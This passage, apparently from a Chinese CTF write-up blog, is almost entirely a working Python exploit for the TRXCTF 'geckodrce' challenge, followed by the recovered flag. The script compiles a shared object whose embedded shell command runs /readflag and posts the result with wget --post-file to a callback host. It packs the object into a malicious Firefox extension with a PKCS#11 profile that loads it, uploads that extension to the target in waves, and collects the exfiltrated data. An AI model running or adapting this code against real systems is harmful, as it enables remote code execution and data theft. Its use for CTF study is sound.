def c_string(value: str) -> str:
    return json.dumps(value)

def make_command(callback_url: str) -> str:
    quoted = shell_quote(callback_url)
    return (
        "flag=/tmp/geckodrce_flag; "
        "/readflag pls > \\"$flag\\" 2>/tmp/geckodrce_err; "
        "(wget -q -O- --post-file=\\"$flag\\" {url} || "
        "busybox wget -q -O- --post-file=\\"$flag\\" {url}) "
        ">/dev/null 2>&1"
    ).format(url=quoted)

def write_payload_source(path: Path, callback_url: str) -> None:
    command = make_command(callback_url)
    source = PWN_C_TEMPLATE.replace("__COMMAND_LITERAL__", c_string(command))
    path.write_text(source, encoding="utf-8")

def run_checked(cmd, cwd: Path) -> None:
    print("[*]", " ".join(str(x) for x in cmd))
    subprocess.run(cmd, cwd=str(cwd), check=True)

def compile_shared_object(workdir: Path, c_path: Path, so_path: Path) -> None:
    if os.name != "nt" and shutil.which("gcc"):
        cmd = ["gcc", "-shared", "-fPIC", "-Os", str(c_path), "-o", str(so_path)]
        run_checked(cmd, workdir)
        if shutil.which("strip"):
            subprocess.run(["strip", str(so_path)], cwd=str(workdir), check=False)
        return

    if shutil.which("docker"):
        volume = f"{workdir.resolve()}:/work"
        script = (
            "apk add --no-cache build-base >/dev/null && "
            "gcc -shared -fPIC -Os /work/pwn.c -o /work/pwn.so && "
            "strip /work/pwn.so"
        )
        run_checked(
            ["docker", "run", "--rm", "-v", volume, "-w", "/work", "alpine:3.23", "/bin/sh", "-lc", script],
            workdir,
        )
        return

    raise RuntimeError("no Linux gcc or docker found; pass --so with a musl-compatible shared object")

def make_profile_b64() -> str:
    pkcs11 = f"""library=
name=NSS Internal PKCS #11 Module
parameters=configdir='sql:.' certPrefix='' keyPrefix='' secmod='secmod.db' flags=readOnly
NSS=trustOrder=75 cipherOrder=100

library={DOWNLOAD_PATH}
name=geckodrce
parameters=
NSS=trustOrder=100 cipherOrder=100
"""
    prefs = 'user_pref("browser.shell.checkDefaultBrowser", false);\\n'
    bio = io.BytesIO()
    with zipfile.ZipFile(bio, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("pkcs11.txt", pkcs11)
        zf.writestr("prefs.js", prefs)
    return base64.b64encode(bio.getvalue()).decode()

def make_background(lo: int, hi: int, concurrency: int, callback_url: str, profile_b64: str) -> str:
    return (
        BACKGROUND_JS
        .replace("__LO__", str(lo))
        .replace("__HI__", str(hi))
        .replace("__CONCURRENCY__", str(concurrency))
        .replace("__CALLBACK_URL__", json.dumps(callback_url))
        .replace("__PROFILE_B64__", json.dumps(profile_b64))
    )

def build_xpi(path: Path, so_bytes: bytes, background_js: str) -> None:
    manifest = {
        "manifest_version": 2,
        "name": "geckodrce-pkcs11",
        "version": "1.0",
        "permissions": [
            "<all_urls>",
            "downloads",
            "webRequest",
            "webRequestBlocking",
        ],
        "background": {"scripts": ["background.js"]},
        "applications": {"gecko": {"id": f"geckodrce-{uuid.uuid4().hex}@example.invalid"}},
    }
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("manifest.json", json.dumps(manifest, separators=(",", ":")))
        zf.writestr("background.js", background_js)
        zf.writestr("pwn.so", so_bytes)

    size = path.stat().st_size
    if size > MAX_XPI_SIZE:
        raise RuntimeError(f"{path} is {size} bytes, over 1 MiB upload limit")

def parse_shards(text: str):
    shards = []
    for item in text.split(","):
        item = item.strip()
        if not item:
            continue
        lo_s, hi_s = item.split("-", 1)
        lo, hi = int(lo_s), int(hi_s)
        if not (1 <= lo <= hi <= 65535):
            raise ValueError(f"bad shard: {item}")
        shards.append((lo, hi))
    if not shards:
        raise ValueError("no shards configured")
    return shards

def normalize_visit_url(target: str) -> str:
    target = target.rstrip("/")
    if target.endswith("/visit"):
        return target
    return target + "/visit"

def default_callback_url(target: str, listen_port: int) -> str:
    host = urllib.parse.urlsplit(target).hostname or ""
    if host in {"127.0.0.1", "localhost", "::1"}:
        return f"<http://host.docker.internal>:{listen_port}/leak"
    raise SystemExit("remote target needs --callback-url pointing to a reachable HTTP endpoint")

def multipart_upload(url: str, filename: str, data: bytes, timeout: int) -> bytes:
    boundary = "----geckodrce-" + uuid.uuid4().hex
    body = bytearray()
    body.extend(f"--{boundary}\\r\\n".encode())
    body.extend(f'Content-Disposition: form-data; name="extension"; filename="{filename}"\\r\\n'.encode())
    body.extend(b"Content-Type: application/x-xpinstall\\r\\n\\r\\n")
    body.extend(data)
    body.extend(f"\\r\\n--{boundary}--\\r\\n".encode())
    req = urllib.request.Request(
        url,
        data=bytes(body),
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return resp.read()

def serve_callback(host: str, port: int, inbox: queue.Queue):
    CallbackHandler.inbox = inbox
    httpd = ReusableTCPServer((host, port), CallbackHandler)
    thread = threading.Thread(target=httpd.serve_forever, daemon=True)
    thread.start()
    return httpd

def build_artifacts(args, callback_url: str, out_dir: Path):
    out_dir.mkdir(parents=True, exist_ok=True)
    c_path = out_dir / "pwn.c"
    so_path = out_dir / "pwn.so"

    if args.so:
        so_bytes = Path(args.so).read_bytes()
        print(f"[+] using supplied shared object: {args.so} ({len(so_bytes)} bytes)")
    else:
        write_payload_source(c_path, callback_url)
        compile_shared_object(out_dir, c_path, so_path)
        so_bytes = so_path.read_bytes()
        print(f"[+] built pwn.so ({len(so_bytes)} bytes)")

    profile_b64 = make_profile_b64()
    shards = parse_shards(args.shards)
    xpis = []
    for idx, (lo, hi) in enumerate(shards, 1):
        js = make_background(lo, hi, args.concurrency, callback_url, profile_b64)
        xpi_path = out_dir / f"geckodrce_{idx}_{lo}_{hi}.xpi"
        build_xpi(xpi_path, so_bytes, js)
        print(f"[+] built {xpi_path.name}: ports {lo}-{hi}, {xpi_path.stat().st_size} bytes")
        xpis.append(xpi_path)
    return xpis

def main() -> int:
    ap = argparse.ArgumentParser(description="TRXCTF geckodrce exploit via geckodriver /session + pkcs11 profile")
    ap.add_argument("--target", default=DEFAULT_TARGET, help="base target URL or direct /visit URL")
    ap.add_argument("--callback-url", help="HTTP endpoint reachable from the target container")
    ap.add_argument("--listen-host", default="0.0.0.0", help="callback bind host for local testing")
    ap.add_argument("--listen-port", type=int, default=18080, help="callback bind port for local testing")
    ap.add_argument("--shards", default=DEFAULT_SHARDS, help="comma-separated inclusive port shards")
    ap.add_argument("--concurrency", type=int, default=384, help="scan workers per XPI")
    ap.add_argument("--waves", type=int, default=2, help="number of upload waves")
    ap.add_argument("--wave-delay", type=float, default=20.0, help="delay between waves")
    ap.add_argument("--visit-timeout", type=int, default=95, help="HTTP timeout for each /visit upload")
    ap.add_argument("--wait", type=int, default=150, help="seconds to wait for callback messages")
    ap.add_argument("--out-dir", default="", help="keep generated artifacts in this directory")
    ap.add_argument("--so", default="", help="use an existing Alpine/musl-compatible pwn.so")
    ap.add_argument("--build-only", action="store_true", help="build XPI files and do not upload")
    args = ap.parse_args()

    visit_url = normalize_visit_url(args.target)
    callback_url = args.callback_url or default_callback_url(args.target, args.listen_port)

    inbox = queue.Queue()
    httpd = None
    if not args.callback_url:
        httpd = serve_callback(args.listen_host, args.listen_port, inbox)
        print(f"[+] callback listening on {args.listen_host}:{args.listen_port}")
    print(f"[+] visit URL: {visit_url}")
    print(f"[+] callback URL: {callback_url}")

    temp_ctx = None
    if args.out_dir:
        out_dir = Path(args.out_dir)
    else:
        temp_ctx = tempfile.TemporaryDirectory(prefix="geckodrce_pkcs11_")
        out_dir = Path(temp_ctx.name)

    try:
        xpis = build_artifacts(args, callback_url, out_dir)
        if args.build_only:
            print("[+] build-only mode; not uploading")
            return 0

        errors = []

        def upload(path: Path, wave: int):
            try:
                data = path.read_bytes()
                print(f"[+] wave {wave}: uploading {path.name}")
                resp = multipart_upload(visit_url, path.name, data, args.visit_timeout)
                print(f"[+] wave {wave}: {path.name} -> {resp.decode(errors='replace')}")
            except Exception as exc:
                errors.append((path.name, wave, exc))
                print(f"[!] wave {wave}: {path.name} upload failed: {exc}")

        threads = []
        for wave in range(1, args.waves + 1):
            if wave > 1:
                print(f"[*] sleeping {args.wave_delay:.1f}s before wave {wave}")
                time.sleep(args.wave_delay)
            for xpi in xpis:
                t = threading.Thread(target=upload, args=(xpi, wave), daemon=True)
                t.start()
                threads.append(t)

        deadline = time.time() + args.wait
        found = None
        last = None
        while time.time() < deadline:
            try:
                item = inbox.get(timeout=1)
            except queue.Empty:
                continue
            last = item
            print("[callback]", item)
            match = FLAG_RE.search(item)
            if match:
                found = match.group(0)
                break

        for t in threads:
            t.join(timeout=0.1)

        if found:
            print(f"[+] flag: {found}")
            return 0
        if args.callback_url:
            print("[*] uploads sent. Check the external callback endpoint for the flag body.")
            return 0
        if last is not None:
            print(f"[-] no flag found; last callback: {last}")
        if errors:
            print(f"[-] upload errors: {errors}")
        return 1
    finally:
        if httpd:
            httpd.shutdown()
        if temp_ctx:
            temp_ctx.cleanup()

if __name__ == "__main__":
    raise SystemExit(main())

# TRX{s0_n0w_I_inst4ll_ff_ext3nsi0ns_and_I_get_rce-ed_wtf!?}
```

[上一篇
2026强网拟态](/%E5%BC%BA%E7%BD%91%E6%8B%9F%E6%80%81/)
[下一篇
codegate2026](/codegate2026/)

[按标签浏览全部文章](/tags/)
